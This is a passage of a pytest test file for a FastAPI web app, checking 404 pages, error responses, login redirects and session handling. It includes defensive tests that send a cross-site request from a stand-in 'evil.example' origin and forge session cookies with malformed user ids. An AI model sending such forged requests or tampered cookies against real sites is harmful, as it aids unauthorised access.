    r = c.get("/no-such-page")
    assert r.status_code == 404 and "找不到" in r.text and NAV not in r.text


def test_a_404_is_still_logged_with_its_status_and_the_activity_row_is_the_clerks(
    logged_in_client, repos, user_with_password
):
    logged_in_client.get("/no-such-page")
    assert logged(repos)[-1] == ("GET", "/no-such-page", 404, user_with_password.id)


def test_other_error_statuses_keep_their_plain_answers(logged_in_client, app):
    r = logged_in_client.post("/export")
    assert (
        r.status_code == 405
        and r.json() == {"detail": "Method Not Allowed"}
        and "allow" in r.headers
    )
    r = logged_in_client.get("/loans/abc")
    assert r.status_code == 422 and r.headers["content-type"].startswith(
        "application/json"
    )
    r = logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        headers={"Origin": "http://evil.example"},
    )
    assert r.status_code == 403 and r.text == "Forbidden"
    anon = other_client(app)
    r = anon.get("/loans", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/login"
    r = anon.post("/loans", data={}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/login"


def test_a_method_not_allowed_on_a_dead_path_is_still_a_404_page_not_a_405(
    logged_in_client,
):
    assert logged_in_client.post("/no-such-page", data={}).status_code == 404
    assert logged_in_client.put("/no-such-page").status_code == 404


def test_http_exceptions_raised_by_pages_other_than_404_are_unchanged(
    app, logged_in_client
):
    from fastapi import HTTPException

    @app.get("/gone")
    def gone():
        raise HTTPException(status_code=410, detail="x")

    @app.get("/denied")
    def denied():
        raise HTTPException(status_code=403, detail="no", headers={"X-Why": "y"})

    @app.get("/missing-by-hand")
    def missing():
        raise HTTPException(status_code=404, detail="custom")

    assert logged_in_client.get("/gone").status_code == 410
    r = logged_in_client.get("/denied")
    assert (
        r.status_code == 403
        and r.headers["x-why"] == "y"
        and r.json() == {"detail": "no"}
    )
    r = logged_in_client.get("/missing-by-hand")
    assert r.status_code == 404 and "找不到" in r.text and NAV in r.text


def test_photo_routes_404_for_missing_keys_still_answer_404_to_an_image_request(
    logged_in_client, app
):
    r = logged_in_client.get(
        "/photos/" + "b" * 32 + ".png", headers={"Accept": "image/*"}
    )
    assert r.status_code == 404
    assert (
        other_client(app)
        .get("/photos/" + "b" * 32 + ".png", follow_redirects=False)
        .status_code
        == 303
    )


# ---- session ids outside what we issued ------------------------------------------------------------


@pytest.mark.parametrize(
    "uid",
    [
        0,
        -1,
        True,
        False,
        2**63,
        2**63 - 1,
        2**64,
        2**70,
        10**40,
        "1",
        "abc",
        1.0,
        1.5,
        [1],
        {"a": 1},
        None,
    ],
)
def test_a_cookie_id_that_is_not_an_issued_id_is_a_visitor_everywhere_and_never_a_500(
    app, repos, user_with_password, uid
):
    c = other_client(
        app,
        cookie_for(app, {"user_id": uid, "session_version": 0}),
        raise_server_exceptions=False,
    )
    for path in ("/", "/items", "/export", "/feedback", "/no-such-page"):
        r = c.get(path, follow_redirects=False)
        assert r.status_code in (303, 404), (path, r.status_code)
        assert NAV not in r.text and BUTTON_MARK not in r.text
    assert (
        c.post(
            "/feedback", data={"screen": "/", "text": "x"}, follow_redirects=False
        ).status_code
        == 303
    )
    assert repos.activity.list_feedback() == [] and logged(repos) == []


def test_the_real_account_with_the_right_version_is_still_recognised(
    app, repos, user_with_password
):
    c = other_client(
        app,
        cookie_for(
            app,
            {
                "user_id": user_with_password.id,
                "session_version": user_with_password.session_version,
            },
        ),
    )
    assert c.get("/export").status_code == 200
